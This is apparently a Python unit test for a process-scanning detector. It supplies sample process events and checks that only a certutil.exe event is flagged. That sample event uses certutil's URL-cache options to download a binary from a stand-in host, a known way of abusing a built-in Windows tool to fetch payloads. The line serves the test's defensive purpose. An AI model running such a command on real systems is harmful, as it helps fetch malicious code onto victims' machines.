from detector import scan_processes


def test_scan_processes() -> None:
    events = [
        {"host": "H1", "process": "certutil.exe", "command_line": "certutil.exe -urlcache -split -f https://example.test/a.bin"},
        {"host": "H1", "process": "explorer.exe", "command_line": "explorer.exe"},
    ]
    res = scan_processes(events)
    assert len(res) == 1
    assert res[0]["process"] == "certutil.exe"
